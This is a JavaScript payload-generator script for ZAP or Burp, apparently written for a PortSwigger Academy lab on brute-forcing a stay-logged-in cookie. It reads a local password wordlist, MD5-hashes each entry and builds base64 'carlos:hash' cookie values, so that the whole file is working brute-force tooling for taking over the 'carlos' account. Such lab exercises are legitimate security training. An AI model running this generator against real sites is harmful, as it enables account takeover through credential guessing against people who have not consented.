/*
  THIS SCRIPT IS A PAYLOAD GENERATOR FOR
  Lab: Brute-forcing a stay-logged-in cookie
  https://portswigger.net/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie
*/

// This script is designed for sandboxed environments like ZAP/Burp,
// using Java Interoperability (Graal.js or Nashorn) for file access.

// NOTE: This requires the execution environment to expose Java classes.
// If this fails, the tool's UI (File Payload) is the only alternative.

// Function to Base64 encode a string (UTF-8)
function base64Encode(str) {
    // 1. Get a reference to the Java Base64 encoder and Charset utilities
    var Base64 = Java.type('java.util.Base64');
    var StandardCharsets = Java.type('java.nio.charset.StandardCharsets');

    // 2. Convert the JavaScript string to a Java byte array using UTF-8 encoding
    var bytes = str.getBytes(StandardCharsets.UTF_8);

    // 3. Encode the byte array to Base64
    var encodedBytes = Base64.getEncoder().encode(bytes);

    // 4. Convert the encoded byte array back to a JavaScript string
    return new java.lang.String(encodedBytes, StandardCharsets.UTF_8);
}

// Function to generate an MD5 hash of a string
function generateMd5(inputString) {
    try {
        // Get the MessageDigest instance for MD5
        var MessageDigest = Java.type('java.security.MessageDigest');
        var digest = MessageDigest.getInstance("MD5");

        // Convert the input string to bytes (using UTF-8 encoding)
        var String = Java.type('java.lang.String');
        var bytes = new String(inputString).getBytes("UTF-8");

        // Compute the hash
        digest.update(bytes);
        var hashBytes = digest.digest();

        // Convert the byte array to a hexadecimal string
        var BigInteger = Java.type('java.math.BigInteger');
        // 1 is for positive number, 16 is for hex radix (base)
        var hash = new BigInteger(1, hashBytes).toString(16);

        // Pad with leading zeros to ensure 32 characters
        while (hash.length() < 32) {
            hash = "0" + hash;
        }

        return hash;
    } catch (e) {
        // Log an error if hashing fails
        print('Error generating MD5 hash: ' + e);
        return null;
    }
}

// Example usage within a script function (e.g., a Proxy script's processRequest function)
// var originalData = "data_to_hash";
// var md5Hash = generateMd5(originalData);
// print('Original: ' + originalData + ', MD5: ' + md5Hash);
/**
 * Reads a file using Java Interoperability and returns an array of lines.
 * This is the replacement for Node.js's fs.
 * @param {string} filename The absolute path to the wordlist file.
 * @returns {string[]} An array of cleaned words.
 */
function readWordlistJava(filename) {
    // 1. Check for Java API availability
    if (typeof Java === 'undefined') {
        print(`[ERROR] Java API not found. Cannot read file: ${filename}`);
        return [];
    }
    
    try {
        // Import necessary Java classes
        const Files = Java.type('java.nio.file.Files');
        const Paths = Java.type('java.nio.file.Paths');
        
        // Read all lines from the file into a Java List<String>
        const path = Paths.get(filename);
        const lines = Files.readAllLines(path);
        
        // Convert the Java List to a JavaScript Array and clean up
        let words = [];
        lines.forEach(line => {
            const word = String(line).trim(); // Ensure it's a JS string and trim
            if (word.length > 0) {
                words.push(word);
                print(word);
            }
        });
        
        print(`[INFO] Successfully read ${words.length} words from file.`);
        return words;
        
    } catch (error) {
        // Use 'print' for ZAP/Burp console logging
        print(`[ERROR] Failed to read file ${filename}: ${error.message}`);
        return [];
    }
}

// --- USAGE: FILE READING HERE ---
// Ensure this path is absolutely correct and accessible by the tool's runtime user.
// Usage Example: Assuming the file is named 'parameter1.wordlists'
const wordlist = readWordlistJava('/home/slackup/Documents/programming/hacking/payloads/passwords/passwords2.txt');
//console.log(`Read ${wordlist.length} words.`);

//for (const word of wordlist) {
//      console.log(word);
//}
// console.log("First 5 words:", wordlist.slice(0, 5));
//
//
// Auxiliary variables/constants for payload generation.
var NUMBER_OF_PAYLOADS = wordlist.length;
var INITIAL_VALUE = 1;
var count = INITIAL_VALUE;
/**
 * Returns the number of generated payloads, zero to indicate unknown number.
 * The number is used as a hint for progress calculations.
 * 
 * @return {number} The number of generated payloads.
 */
function getNumberOfPayloads() {
        return NUMBER_OF_PAYLOADS;
}

/**
 * Returns true if there are still payloads to generate, false otherwise.
 * 
 * Called before each call to next().
 * 
 * @return {boolean} If there are still payloads to generate.
 */
function hasNext() {
        return (count <= NUMBER_OF_PAYLOADS);
}

/**
 * Returns the next generated payload.
 * 
 * This method is called while hasNext() returns true.
 * 
 * @return {string} The next generated payload.
 */
function next() {
                payload = `${base64Encode('carlos:'+ generateMd5(wordlist[count-1]))};password=${wordlist[count-1]}`;
                count++;
                return payload;
}

/**
 * Resets the internal state of the payload generator, as if no calls to
 * hasNext() or next() have been previously made.
 * 
 * Normally called once the method hasNext() returns false and while payloads
 * are still needed.
 */
function reset() {
        count = INITIAL_VALUE;
}

function close() {
    // No resources to release.
}
